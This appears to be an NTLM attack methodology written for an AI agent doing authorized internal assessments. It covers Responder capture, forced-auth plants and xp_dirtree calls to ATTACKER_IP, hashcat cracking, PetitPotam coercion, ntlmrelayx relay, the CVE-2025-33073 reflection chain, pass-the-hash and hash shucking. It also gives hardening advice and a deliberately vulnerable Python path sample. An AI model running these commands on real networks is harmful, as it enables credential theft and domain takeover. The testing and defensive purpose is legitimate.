---
technology: "NTLM"
kind: bug-bounty-methodology
audience: ai-agent
family: directory-services
version: "1.2"
source: "corpus-mined field methodology (38 machines) expanded to the vault standard 2026-12-03; hash-shucking supplement 2026-12-03 (TrustedSec, Austin Coontz)"
last-refresh: "2026-12-03"
provenance: "corpus-mined (38 machines) + upstream-verified: [MS-NLMP] protocol page (v38.0), impacket ntlmrelayx.py source (server families, stopping conditions), Responder README (poisoners, rogue services, -m 7500 Kerberos capture, analyze mode), PetitPotam README (MS-EFSRC, CVE-2021-36942, no-creds-vs-DC), hashcat v8 example table (5600/5500/7500/1000). Signing-context family (netexec probe lines) observed in 42 files. Lab-safe placeholders (ATTACKER_IP, 198.51.100.x, example.com). Verified 2026-11-12. ENRICHMENT 2026-12-03 (standard-expansion): deepened each phase to command→expected-output with decision points and evidence capture; added scope/noise discipline, VULNERABLE/SECURE posture pairs, a current-year-weighted CVE quick table, a falsifiable coverage closeout, and a References trail. Sources consulted this pass: Synacktiv CVE-2025-33073 in-depth analysis (reflection mechanism, dnstool/PetitPotam/ntlmrelayx+krbrelayx commands, mrxsmb.sys patch), NVD CVE-2025-33073, Check Point CVE-2025-24054 in-the-wild writeup, NVD/CISA CVE-2024-43451, Microsoft MSRC 'Mitigating NTLM relay attacks by default' (Dec 2024, EPA defaults Server 2025), Microsoft SMB security hardening + SMB signing docs (24H2/Server 2025 signing-required default), KB5135557 NTLM signing rollout (2026-11 / 2027-05), Microsoft LDAP signing doc + ADV190023, Microsoft 'disabling NTLM by default' roadmap, Netwrix ESC8 note, hashcat example-hash table. Hash-shucking supplement 2026-12-03: NT-candidate modes 27000/27100/31500/31600/35300/35400 (verified against the hashcat example-hash table and PR #2607), reuse-proof workflow, sourcing, and limits — rewritten from TrustedSec 'Holy Shuck! Weaponizing NTLM Hashes as a Wordlist' (Austin Coontz, 2025-12-09). See ## References."
---

# NTLM bug bounty methodology

Target model: internal segment 198.51.100.0/24, DC dc01.example.com
(198.51.100.10), attacker at ATTACKER_IP. Foothold: none needed for capture;
network position + one credential for relay tooling. Companion overview:
[[ntlm|NTLM]]. Cross-units: relay-to-CA in [[ad-cs]], relay-to-LDAP rights in
[[ad-acl]]/[[ldap-ad]], kerberos fallback in [[kerberos]], hash sources in
[[ntds]]/[[windows-secrets]].

**Scope note.** NTLM testing touches real user and machine credentials and real
name resolution. Everything below is for an authorized internal assessment or a
program that explicitly scopes internal AD. Capture tooling is passive-looking
but intercepts live authentication; relay and coercion are state-changing.
Honour the rules of engagement, prefer single-shot probes to volume, and read
[Scope and noise discipline](#scope-and-noise-discipline) before you run
Responder on any segment you did not build.

## Where the money is (triage table)

NTLM has two independent win conditions and you decide which in the first
fifteen minutes. **Capture→crack** turns a network position into a *password*
(works offline, survives nothing if passwords are strong). **Coerce→relay**
turns the same position into *access as the victim* (no password ever, works
even when the hash is uncrackable — but every mitigation below kills a specific
lane). On a modern estate the relay lanes are an audit of which mitigations are
absent, so Phase 0 posture is what ranks the rest of the engagement.

| Surface | Gate | Min privilege | Payoff |
|---|---|---|---|
| Responder poisoning | LLMNR/NBT-NS/mDNS live | network position | NetNTLMv1/v2 hashes (crack) |
| Forced-auth plants (.scf/.lnk/UNC) | writable share or SQL exec | that access | hash from a specific user |
| NetNTLMv2 crack | hash in hand + wordlist | offline | plaintext password |
| NetNTLMv1 (fixed challenge) | downgrade client + crack infra | rogue server | mass plaintext |
| Relay → SMB | target signing off | coerced/relayed auth | exec/shares as victim |
| Relay → LDAP | base [[ad-acl]] writes reachable | coerced machine auth | RBCD/ACL abuse |
| Relay → HTTP (AD CS) | certsrv over HTTP (ESC8) | coerced auth | cert as victim |
| Reflection (CVE-2025-33073) | victim SMB signing off, unpatched | DNS write + 1 domain acct | SYSTEM on the victim itself |
| Pass-the-hash | NT hash (from [[ntds]] etc.) | hash possession | direct auth |
| SOCKS session park | any successful relay | relay live | menu of victim sessions |

Phase order: 0 posture audit → 1 capture → 2 crack → 3 coerce+relay → 4
target-specific abuse → 5 PTH. **Fastest path to impact** on an unknown
internal: Phase 0 `--gen-relay-list` + a coercion primitive straight into Phase
3; cracking (Phase 2) is the fallback when no relay lane survives.

## Phase 0 — Posture audit (what lanes exist)

Precondition: network reachability to the segment and (for authenticated
probes) one low-privilege credential. Goal: enumerate signing posture per host,
so every later phase targets a host you already proved is relay-able.

```bash
nxc smb 198.51.100.0/24 --gen-relay-list targets.txt   # hosts with signing:False
nxc smb 198.51.100.10 -u 'guest' -p ''                 # probe line: (signing:True/False)
responder -I tun0 -A                                   # analyze mode: passive, poison-free look
#                                                        at how much LLMNR/NBT-NS traffic exists
```

Expected output: a probe line per host, e.g.
`SMB  198.51.100.20  445  WEB01  [*] Windows ... (signing:False) (SMBv1:False)`.
`targets.txt` ends up holding exactly the `signing:False` hosts — that file is
your Phase 3 `-tf` input.

Reading it: every `signing:False` host is an SMB relay lane; DCs default to
required signing (probe shows True) — do not plan SMB relay at them. LDAP relay
works when the DC allows unsigned/simple binds (see [[ldap]] ADV190023 notes).
HTTP relay needs the endpoint to accept NTLM without EPA — the classic is AD CS
web enrollment.

Decision point: **count the `signing:False` hosts.** Many → relay-to-SMB is your
lane (Phase 3, plain exec). Zero member hosts but LDAP binds are unsigned →
relay-to-LDAP for [[ad-acl]]/RBCD. Everything signed and LDAP channel-bound →
you are in a hardened estate; pivot to capture+crack (Phases 1–2), to AD CS HTTP
(ESC8, if certsrv is HTTP without EPA), or to reflection (CVE-2025-33073) if an
unpatched member has signing off.

**Posture-defines-the-estate context (verify per target).** Microsoft moved the
defaults under you, so the age of the estate changes which lanes are live:

- **SMB signing** is *required by default* starting Windows 11 24H2 and Windows
  Server 2025 for both inbound and outbound connections (Home edition excepted;
  Server 2025's documented default is outbound — confirm inbound on the host).
  Pre-24H2 members default to "not required" → still the common relay lane.
- A separate **NTLM signing** rollout (KB5135557) has clients *offering* NTLM
  signing from 2026-11-10 and secure servers *requiring* it from 2027-05.
- **LDAP channel binding** on Server 2025 DCs defaults to "When supported" with
  auditing on; signing-enforcement default varies by source — verify the
  effective policy before assuming LDAP relay is dead.
- **AD CS**: EPA defaults for web enrollment and LDAP shipped with Server 2025
  (MSRC, Dec 2024), but installing the Web Enrollment role still turns on HTTP +
  NTLM, and HTTPS-with-EPA takes extra configuration — ESC8 remains common.

Evidence to capture: the raw `(signing:True/False)` probe lines and the
generated `targets.txt`. That table is the backbone of the report's "which
mitigations are absent" narrative.

**VULNERABLE / SECURE — SMB signing posture (the lane itself).** Signing is a
configuration property, not application code; the pair below is what you are
really testing for.

```text
# VULNERABLE — member server, signing not required (pre-24H2 default)
HKLM\SYSTEM\CurrentControlSet\Services\LanManServer\Parameters
    RequireSecuritySignature = 0      # probe shows (signing:False) → relay lane

# SECURE — signing required inbound (24H2 / Server 2025 default, or GPO-enforced)
    RequireSecuritySignature = 1      # probe shows (signing:True) → SMB relay dies here
# GPO: "Microsoft network server: Digitally sign communications (always)" = Enabled
```

## Phase 1 — Capture (Responder)

Precondition: network position on a broadcast/multicast segment where clients
do LLMNR/NBT-NS/mDNS lookups (most flat corporate VLANs). Goal: harvest
NetNTLMv1/v2 responses for cracking — or Kerberos AS-REQ hashes when clients
refuse NTLM.

```bash
# tune the challenge for v1 crackability (edit Responder.conf when needed)
#   [Challenge] 1122334455667788
sudo responder -I tun0 -v                    # SMB+HTTP poisoners + rogue servers
# craft the plant when you need a SPECIFIC user (observed pattern):
#   .scf/.lnk with icon path \\\\ATTACKER_IP\\share\\x.ico  on a browsed share
```

Expected output lines:
`[SMB] NTLMv2-SSP Client : …, DOMAIN\user : 1122… : <response>` — crackable, NOT
passable. Kerberos-fallback clients hand you AS-REQ hashes → `hashcat -m 7500`.
Responder writes each capture to `logs/` as `*-NTLMv2-SSP-*.txt` (one line per
account, deduplicated) — crack from the file, not the console.

Forced-auth plants (when you have a writable share or a SQL exec primitive, and
you want a *named* victim rather than whoever happens to resolve a typo):

```bash
# drop an auto-triggering artifact on a share users browse; the icon/UNC fetch authenticates
# .scf (Explorer reads [Shell] IconFile on folder view), .lnk, .url, or a desktop.ini
# SQL exec primitive → coerce the SQL service account:
#   EXEC master..xp_dirtree '\\ATTACKER_IP\share'     (also xp_fileexist, xp_subdirs)
```

Expected: an inbound SMB auth to Responder/your listener from the share-browsing
user or the SQL service account, captured as above. This is the live technique
behind the 2024–2025 "open a file, leak a hash" CVEs (see the CVE table):
**CVE-2025-24054** makes a `.library-ms` file start SMB auth to an attacker host
on mere Explorer interaction (exploited in the wild, March 2025);
**CVE-2024-43451** is the same hash-disclosure-on-interaction class. Same
capture, different trigger.

Decision point: got a v2 hash → Phase 2 (crack) *or* skip straight to Phase 3
(relay needs no crack). Got only strong passwords that will not crack → relay is
the answer, not more wordlists.

Evidence to capture: the exact `logs/*.txt` line (redact the response bytes in
the report if the program requires), the poisoned query name, and timestamps.
For a plant, keep the artifact file and note where it was placed and who
triggered it. **Do not** leave plants on production shares after the test — clean
them up and record removal.

**VULNERABLE / SECURE — forced auth from user-controlled paths (code-level).**
Web/app code that lets a user steer a Windows file or SMB API at an
attacker-chosen host turns any app into a hash-leak primitive:

```python
# VULNERABLE — user controls a path that becomes a UNC → outbound SMB → NTLM leak
@app.get("/preview")
def preview(src):                       # src = "\\\\ATTACKER_IP\\share\\x"
    return open(fr"{src}").read()       # Windows resolves the UNC and authenticates

# SECURE — reject UNC/remote, resolve against a fixed root, never touch attacker hosts
import os
ROOT = r"C:\app\assets"
def preview(src):
    p = os.path.normpath(os.path.join(ROOT, src))
    if not p.startswith(ROOT) or "\\\\" in src or src.startswith("\\\\"):
        raise ValueError("bad path")
    return open(p).read()
```

## Phase 2 — Crack

Precondition: a captured NetNTLMv1/v2 or Kerberos hash and a wordlist/crack rig.
Goal: recover plaintext (a password win that often unlocks reuse across the
estate).

```bash
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt   # NetNTLMv2
hashcat -m 5500 netntlmv1.txt …                                  # NetNTLMv1/+ESS — rainbow-table tier
john --format=netntlmv2 --wordlist=… hash
```

Expected: hashcat prints `Status: Cracked` and the recovered password after the
hash on success; `Exhausted` if the wordlist missed. Mode map (hashcat
example-hash table): **5600** NetNTLMv2, **5500** NetNTLMv1(+ESS), **7500**
Kerberos AS-REQ (etype 23), **1000** raw NT (for hashes from [[ntds]]/
[[windows-secrets]], not from capture).

NetNTLMv1 special case: if you control the rogue server's challenge, fix it to
`1122334455667788`. A v1 response to a *fixed* challenge is not a wordlist
problem — it is precomputation: feed it to a DES rainbow-table service
(crack.sh-style) and the NT hash falls out regardless of password strength. That
converts a crack win into a *pass-the-hash* win (Phase 5).

Decision point: crack fails on strong passwords → the hash was never the goal;
pivot to Phase 3 (relay works without knowing the password). Crack succeeds →
spray the plaintext across the estate (respecting lockout policy; low volume)
and check for privileged reuse.

Evidence to capture: the mode used, the cracked account (not the plaintext in
full in a shared report unless required — mask it), and where the credential
then worked. Do not run a cracking cluster against the client's hashes without
that being in scope; offline cracking of *your own* capture is standard, mass
cracking of a dumped DIT is a separate authorization.

## Phase 3 — Coerce + relay

Precondition: a relay lane identified in Phase 0 (a `signing:False` SMB host, an
unsigned-LDAP DC, or an HTTP NTLM endpoint without EPA) **and** a way to make a
victim authenticate (coercion primitive or a Phase-1 plant). Goal: authenticate
to a target of your choosing *as the victim*, no password needed. **Listener
first, coercion second** — the relay must own the port before the auth arrives.

```bash
# listener first: relay SMB auth into LDAP with a computer-account add (RBCD setup)
impacket-ntlmrelayx -t ldap://198.51.100.10 --delegate-access --remove-mic \
  -smb2support                    # add --delegate-access for delegation-abuse chains
# or into the CA's web enrollment (full chain in [[ad-cs]]):
impacket-ntlmrelayx -t http://198.51.100.20/certsrv/ -smb2support
# or plain exec on a signing-off host:
impacket-ntlmrelayx -tf targets.txt -smb2support                # targets.txt = signing:False hosts

# then coerce a machine (PetitPotam — MS-EFSRC; no creds needed against a DC):
python3 PetitPotam.py ATTACKER_IP 198.51.100.10     # CVE-2021-36942 was an incomplete fix
# humans coerce via plants from Phase 1 (do NOT run responder poisoners on the relay ports:
#   disable SMB/HTTP in Responder.conf so the relay owns those ports)
```

Expected output: ntlmrelayx logs the inbound auth and the relayed action, e.g.
`[*] Authenticating against ldap://198.51.100.10 as EXAMPLE\WEB01$ SUCCEED`
followed by the action result (`[*] Delegation rights modified successfully!` or
a dumped SAM for an SMB target). A failure line naming signing
(`SMB signing is required`) means Phase 0 misread the target — drop it from
`targets.txt`.

The `--remove-mic` flag is the **CVE-2019-1040** "drop-the-MIC" primitive
(message-integrity-code bypass) — needed on older stacks to strip the MIC so the
relayed auth is accepted; on patched DCs it no longer helps, which is itself a
posture signal.

ntlmrelayx server families (source-verified): SMB, HTTP, WCF, RAW, RPC, WinRM,
WinRMS, MSSQL, RDP — target URLs select the client. `-socks` parks sessions into
an interactive menu (field-observed), `-wh`/`-w` for wpad-style augmentation,
`-6` for IPv6/DHCPv6 lanes.

Coercion primitives (choose by what RPC interface the victim exposes; try the
next when one is patched): **PetitPotam** (MS-EFSRC, `EfsRpc*`, needs no creds
vs a DC), **PrinterBug/SpoolSample** (MS-RPRN, spooler), **DFSCoerce**
(MS-DFSNM), **ShadowCoerce** (MS-FSRVP), or **Coercer** which sweeps all known
methods. One `Coercer coerce -u user -p pass -t 198.51.100.10 -l ATTACKER_IP`
line enumerates which are live — low volume, one target.

Decision points per target: SMB → signing check (Phase 0); LDAP → plain LDAP
only (LDAPS breaks relay absent channel-binding gaps) and the useful writes are
[[ad-acl]] primitives; MSSQL → `--q` query exec; WinRM → command exec; HTTP →
endpoint-specific ([[ad-cs]] for certsrv). Cross-ref: what relayed-LDAP rights
buy is [[kerberos]] RBCD — the two units share the escalation.

Evidence to capture: the ntlmrelayx `SUCCEED` line (identity + target), the
action result (added machine account name, issued cert, dumped hive), and the
coercion command. Relay windows are short — if you need the session later, use
`-socks` rather than re-coercing (re-coercion is extra noise and extra auth
events).

**VULNERABLE / SECURE — LDAP relay lane (DC config).**

```text
# VULNERABLE — DC accepts unsigned / simple LDAP binds, no channel binding
LDAP server signing requirements           = None
LDAP channel binding                        = Never        # relay to ldap:// works

# SECURE — signing required + channel binding enforced (ADV190023 / Server 2025 posture)
LDAP server signing requirements           = Require signing
LDAP channel binding                        = When supported / Always
# → relayed NTLM over LDAP is rejected; the [[ad-acl]]/RBCD lane closes
```

**Reflection — CVE-2025-33073 (live 2025 technique).** When a member has SMB
signing *off* and is unpatched (pre-June-2025), you do not need a third-party
target at all: you coerce the victim's machine account and reflect its own
SYSTEM authentication back to itself over SMB (or Kerberos), yielding command
execution / SAM dump as SYSTEM on that host. Mechanism (Synacktiv): register a
DNS record whose name embeds marshalled target information so LSASS strips the
suffix back to the local hostname and treats the auth as a local call. One
domain account (to add the DNS record) is the only credential needed.

```bash
# 1) add a DNS record whose name carries marshalled target info, pointed at the victim
dnstool.py -u 'EXAMPLE\user' -p pass 198.51.100.10 -a add \
  -r 'srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' -d 198.51.100.20
# 2) relay listener (NTLM path):
impacket-ntlmrelayx -t 198.51.100.20 -smb2support
#    Kerberos path: krbrelayx -t 198.51.100.20 -smb2support  (drop NTLM mechtype so Negotiate picks Kerberos)
# 3) coerce the victim to the crafted name:
python3 PetitPotam.py -u user -p pass -d EXAMPLE \
  'srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' SRV01.example.com
```

Expected: the relay dumps SRV01's SAM (via RemoteRegistry) or runs a command as
SYSTEM. Precondition is strict — **signing not enforced on the victim**; the June
2025 patch (`mrxsmb!SmbCeCreateSrvCall` now rejects targets carrying marshalled
info) blocks the DNS-record path, and enforcing SMB signing blocks it even
unpatched. Evidence: the DNS record you added (remove it afterward), the coercion
line, the SYSTEM result. Gate this one explicitly in the RoE — it is a
state-changing SYSTEM-level action against a specific host.

## Phase 4 — Target-specific abuse (pointers)

Each is a full chain in its own unit; this phase is the hand-off map. The common
shape: relayed/coerced identity → a write or an issuance → a credential you then
replay.

- LDAP relay + `--delegate-access` → new machine account + RBCD write → S4U
  impersonation ([[kerberos]], [[ad-acl]]). Evidence: the added computer account
  SAMAccountName + the `msDS-AllowedToActOnBehalfOfOtherIdentity` write.
- certsrv relay → cert as victim → PKINIT → their NT hash ([[ad-cs]]; includes a
  Kerberos-relay variant). ESC8 persists because Web Enrollment ships HTTP+NTLM
  and HTTPS-with-EPA is extra config (Netwrix). Evidence: the issued cert + the
  PKINIT TGT.
- SMB relay to signing-off host → SAM/LSA dump of that host ([[windows-secrets]])
  or service exec. Evidence: the dumped secrets file / the exec proof.

Decision point: pick the chain by what the relayed identity *is*. A coerced
**machine account** (DC$ from PetitPotam) → LDAP/RBCD or AD CS. A captured
**user** → SMB exec where that user is local admin, or credential reuse.

## Phase 5 — Pass-the-hash (when you hold the NT hash)

Precondition: possession of an NT hash (raw, 32 hex) from [[ntds]],
[[windows-secrets]], or a fixed-challenge v1 crack (Phase 2). Goal: authenticate
directly, no plaintext.

```bash
impacket-psexec    -hashes :31d6fe0d16ae931b73c59d7c0e089c0f example.com/administrator@198.51.100.10
impacket-wmiexec  -hashes :31d6…0f example.com/administrator@198.51.100.10
evil-winrm -i 198.51.100.10 -u administrator -H 31d6fe0d16ae931b73c59d7c0e089c0f   # field-observed
nxc smb 198.51.100.10 -u administrator -H 31d6…0f --local-auth
```

Expected: a shell / command output, or for the nxc validation line a
`(Pwn3d!)` suffix when the hash grants admin. Validate with `nxc` (one request)
before reaching for an exec tool — it confirms the hash works without dropping a
service binary.

PTH is NTLM-specific: the hash rides SESSION SETUP (or Kerberos RC4 where
allowed — an observed engagement notes the getTGT-with-hash Kerberos form; see
[[kerberos]] overpass-the-hash). Works for local SAM hashes
([[windows-secrets]]) and DIT hashes ([[ntds]]) alike. `--local-auth` targets the
local SAM account (lateral movement via a reused local-admin hash); omit it for a
domain account.

Decision point: hash works but not admin → it is still an identity for
enumeration/BloodHound ([[ldap-ad]]); hash works and `Pwn3d!` → dump that host's
secrets and repeat. Evidence: the auth-success line, the command proof, and the
source of the hash (so the report chains cleanly back to the original finding).

## Scope and noise discipline

What NOT to do at volume, and what to gate explicitly:

- **Responder poisoning is not passive.** It answers real users' name lookups and
  can break resolution for others on the segment. Run `-A` (analyze) first to
  confirm there is LLMNR/NBT-NS traffic worth poisoning; only enable poisoners on
  a segment the RoE covers; never on a shared production VLAN without sign-off.
- **One coercion method, one target at a time.** `Coercer` can sweep every RPC
  method against every host — that is a scan, not a probe. Enumerate methods
  against a single intended victim; each coercion is a real authentication event
  in the logs.
- **Do not flood for relay.** A relay needs *one* coerced auth. Repeated coercion
  to "make sure" is pure noise; use `-socks` to hold the session instead.
- **Cracking scope is narrow.** Offline cracking of hashes you captured is
  standard; standing up a cluster against a dumped DIT, or spraying cracked
  passwords estate-wide, are separate authorizations — respect lockout policy and
  keep spray volume low.
- **State-changing actions are gated.** Adding a machine account, writing RBCD,
  issuing a cert, adding a DNS record (CVE-2025-33073), dumping SAM — name each in
  the RoE and undo what you can (remove added accounts/records/plants) and record
  the cleanup.
- **Placeholders in reports.** Use `ATTACKER_IP`, `198.51.100.0/24`,
  `example.com`; redact captured response bytes and full plaintext unless the
  program requires them.

## Hardening read-back (what kills each phase)

- Phase 1/2 die with LLMNR/NBT-NS disabled by GPO + SMB signing required.
- Phase 3 dies with signing everywhere, LDAPS channel-binding enforced
  (ADV190023), EPA on HTTP endpoints (KB5005413), and EFSRPC hardening.
- Reflection (CVE-2025-33073) dies with SMB signing enforced on the victim, or
  the June 2025 patch.
- Phase 5 survives everything except NTLM removal — the eventual answer is
  Kerberos-only estates ([[kerberos]]). Microsoft has deprecated NTLM (June 2024)
  and is moving to disable it by default in future Windows (Negotiate tries
  Kerberos first; IAKerb/local-KDC cover legacy) — track the estate's position on
  that roadmap, because it reorders every lane above.

## CVE quick table (verified, current-year weighted)

| CVE | Component | Technique it defines | Status / fix |
|---|---|---|---|
| CVE-2025-33073 | Windows SMB client (`mrxsmb.sys`) | NTLM/Kerberos **reflection** — coerce a machine to a DNS name carrying marshalled target info; auth bounces back as SYSTEM on a signing-off host. No third-party target needed. | Fixed Jun 2025; SMB signing blocks even unpatched. Live technique. |
| CVE-2025-24054 | Windows Explorer / `.library-ms` | **Forced-auth plant** — a `.library-ms` file triggers SMB auth to an attacker host on mere interaction → NetNTLMv2 capture. | Patched 2025-03-11; **exploited in the wild** (CISA KEV). Live capture trigger. |
| CVE-2024-43451 | Windows NTLM | NTLMv2 hash-disclosure spoofing — minimal-interaction file leaks the hash; same capture class as above. | Patched 2024-11; exploited (CISA KEV). |
| CVE-2019-1040 | Windows NTLM (MIC) | **Drop-the-MIC** — strip the message integrity code so a relayed/tampered NTLM auth is accepted; the `--remove-mic` primitive. | Old; one-line context. Patched DCs reject it (a posture signal). |
| CVE-2021-36942 | MS-EFSRC (PetitPotam) | Coercion of machine auth (incl. DCs) with no creds — the canonical relay trigger. | Old; incomplete initial fix. One-line context. |

Current-year reading: 2025 shifted NTLM from "capture/relay on flat networks" to
two specific live techniques — the `.library-ms` forced-auth family
(CVE-2025-24054 / CVE-2024-43451 class, actually exploited) and SMB reflection
(CVE-2025-33073, which needs no relay target). Both are gated by the same
mitigation you already audit in Phase 0: **SMB signing**. The older rows define
primitives (`--remove-mic`, PetitPotam) still used as building blocks, not
standalone findings.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. For each, record the method,
the hosts, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A relay-able SMB lane exists on the segment | every host probes `(signing:True)` — `--gen-relay-list` returns empty |
| Name-resolution poisoning yields a usable hash | `responder -A` shows no LLMNR/NBT-NS traffic, or every client refuses the rogue server |
| A captured NetNTLMv2 cracks to a reused password | wordlist exhausts and the password is not in any list you are authorized to run |
| Coerced machine auth relays to LDAP for an ACL/RBCD write | signing required + channel binding enforced → every bind rejected |
| certsrv is relay-able (ESC8) | enrollment endpoint is HTTPS with EPA enforced, or NTLM is refused |
| A signing-off host is reflection-vulnerable (CVE-2025-33073) | host is patched (post-Jun-2025) or enforces SMB signing |
| A held NT hash authenticates somewhere privileged | PTH is rejected everywhere / local-admin reuse does not exist |

The claim you can rarely close from outside: whether NTLM is still *reachable* at
all once an estate adopts the disable-by-default roadmap — name the estate's
roadmap position as a point to confirm with the customer, not a property you
proved on the wire.

## Tool map (prose)

Responder (poisoning + rogue servers + analyze mode), impacket ntlmrelayx
(relay framework), PetitPotam and Coercer (MS-EFSRC/MS-RPRN coercion; add
PrinterBug/SpoolSample for MS-RPRN, DFSCoerce for MS-DFSNM, ShadowCoerce for
MS-FSRVP), krbrelayx + dnstool (the Kerberos-relay and DNS-record half of the
CVE-2025-33073 reflection chain), netexec / crackmapexec (posture probe +
`--gen-relay-list` + PTH validation), hashcat modes 5600/5500/7500 (capture
crack) and 1000 (raw NT), evil-winrm (WinRM PTH shell), impacket
psexec/wmiexec/atexec/smbexec (PTH exec family), xurl-style .scf/.lnk plants are
hand-rolled. BloodHound (via [[ldap-ad]]) maps who the relayed identity can
escalate through.

## References

- [MS-NLMP] NT LAN Manager (NTLM) Authentication Protocol — https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/b38c36ed-2804-4868-a9ff-8dd3182128e4
- Responder — https://github.com/lgandx/Responder
- impacket (ntlmrelayx) — https://github.com/fortra/impacket
- PetitPotam — https://github.com/topotam/PetitPotam
- Synacktiv, "NTLM reflection is dead, long live NTLM reflection! — An in-depth analysis of CVE-2025-33073" (mechanism, dnstool/PetitPotam/ntlmrelayx+krbrelayx commands, mrxsmb.sys patch) — https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025
- NVD, CVE-2025-33073 (Windows SMB client EoP) — https://nvd.nist.gov/vuln/detail/CVE-2025-33073
- Check Point Research, CVE-2025-24054 NTLM exploit in the wild — https://research.checkpoint.com/2025/cve-2025-24054-ntlm-exploit-in-the-wild/
- NVD, CVE-2024-43451 (NTLMv2 hash disclosure spoofing) — https://nvd.nist.gov/vuln/detail/CVE-2024-43451
- Microsoft MSRC, "Mitigating NTLM relay attacks by default" (EPA defaults, Server 2025), Dec 2024 — https://msrc.microsoft.com/blog/2024/12/mitigating-ntlm-relay-attacks-by-default
- Microsoft, SMB security hardening (Windows Server 2025 / Windows 11 24H2 signing-required default) — https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-security-hardening
- Microsoft, Control SMB signing behavior — https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing
- Microsoft, KB5135557 NTLM signing improvements (2026-11 / 2027-05 rollout) — https://support.microsoft.com/help/5135557
- Microsoft, LDAP signing / channel binding — https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing
- Microsoft MSRC, ADV190023 (LDAP channel binding and signing) — https://msrc.microsoft.com/en-us/security-guidance/advisory/ADV190023
- Microsoft, "Advancing Windows security: disabling NTLM by default" (deprecation roadmap) — https://techcommunity.microsoft.com/blog/windows-itpro-blog/advancing-windows-security-disabling-ntlm-by-default/4489526
- Netwrix, "ESC8 is still the most common AD CS finding we see" — https://netwrix.com/en/resources/blog/esc8-ad-cs/
- hashcat example hashes (modes 5600/5500/7500/1000) — https://hashcat.net/wiki/doku.php?id=example_hashes

## Supplement (2026-12-03) — hash shucking: NT hashes as the wordlist

### The technique

Plaintext recovery is not the only thing a captured NT-based hash is good for. Wherever the NT hash is the underlying key — NetNTLMv1/v2 challenge-responses, Kerberos RC4 (etype 23) roasts, DCC/DCC2 cached credentials — you can skip recovery entirely: feed a list of NT hashes (one 32-hex value per line) as the *wordlist* to Hashcat's NT-candidate modes. A match proves password reuse against an account whose NT hash you already hold; from there either recover the plaintext from that NT hash (mode 1000 — roughly 100× faster than the roast formats on comparable hardware) or skip recovery and pass the hash directly (Phase 5).

| Target hash type | Password mode | NT-candidate mode |
|---|---|---|
| NetNTLMv1 / NetNTLMv1+ESS | 5500 | 27000 |
| NetNTLMv2 | 5600 | 27100 |
| Domain Cached Credentials (DCC) | 1100 | 31500 |
| Domain Cached Credentials 2 (DCC2) | 2100 | 31600 |
| Kerberos 5 etype 23, TGS-REP | 13100 | 35300 |
| Kerberos 5 etype 23, AS-REP | 18200 | 35400 |
| Kerberos 5 etype 23, AS-REQ pre-auth | 7500 | none exists |

```bash
# a captured challenge-response vs. a DC-sourced NT wordlist — a hit is proven reuse, not a password
hashcat -m 27100 netntlmv2.txt nt_wordlist.txt
```

### Where the NT wordlist comes from

Richest source: an NTDS/DCSync dump with history — [[ntds]], `secretsdump … -history -user-status`: password history multiplies the candidate set and exposes rotation patterns (historical NT hashes frequently match accounts still using an old password elsewhere). Next: SAM/SECURITY hive extractions ([[windows-secrets]]) — weaker, because LAPS and sparse local-account reuse limit the hit rate. Same-estate hashes give the best return; the power case is multi-domain and trust scenarios — NT hashes from a controlled domain, NT-based captures from the target, reuse validated in minutes and lateral-movement targets prioritized.

### Discipline and limits

- Candidates are exact 32-hex NT strings — wordlist rules do not apply (mangling a hash destroys it as a candidate); current hashcat releases skip lines that are not 32 hex digits instead of mis-hashing them.
- NT-candidate modes are not faster than their password modes — the win is validating *unrecoverable* passwords: a 60-character passphrase proves reuse exactly as fast as a weak one.
- Kerberos etypes 17/18 (AES) keys are not NT-derived — shucking does not apply; the AES password modes (19600/19700, 32100/32200) are the only lane ([[kerberos]]). An AES-only domain that refuses RC4 closes the roast-shuck lane entirely.
- Report craft: the finding is *reuse plus demonstrated access* (the PtH action), never "password cracked" — cite the matched hash pair, the account, and the authenticated action.

### References (Supplement, added 2026-12-03)

- TrustedSec — "Holy Shuck! Weaponizing NTLM Hashes as a Wordlist" (Austin Coontz, 2025-12-09; accessed 2026-12-03) — https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist
- Sam Croley — "What the Shuck? Layered Hash Shucking" (talk; the original research) — https://www.youtube.com/watch?v=OQD3qDYMyYQ
- hashcat example hashes (NT modes 27000/27100/31500/31600/35300/35400) — https://hashcat.net/wiki/doku.php?id=example_hashes
- hashcat PR #2607 — "Cracking NetNTLMv1/v2 using NT hashes" — https://github.com/hashcat/hashcat/pull/2607
- Scott Brady — "Beware of password shucking" (the layered-hash original) — https://www.scottbrady.io/authentication/beware-of-password-shucking

*Supplement added 2026-12-03: hash shucking — NT hashes as wordlist candidates against every NT-keyed capture (mode table above), the reuse-proof workflow, sourcing from [[ntds]] and [[windows-secrets]], and the rules/AES limits — rewritten from the TrustedSec article (Austin Coontz); mode numbers verified against the hashcat example-hash table and PR #2607. Extends Phase 2 (Crack) and Phase 5 (PtH); no existing content altered beyond the frontmatter version/source/provenance bump.*
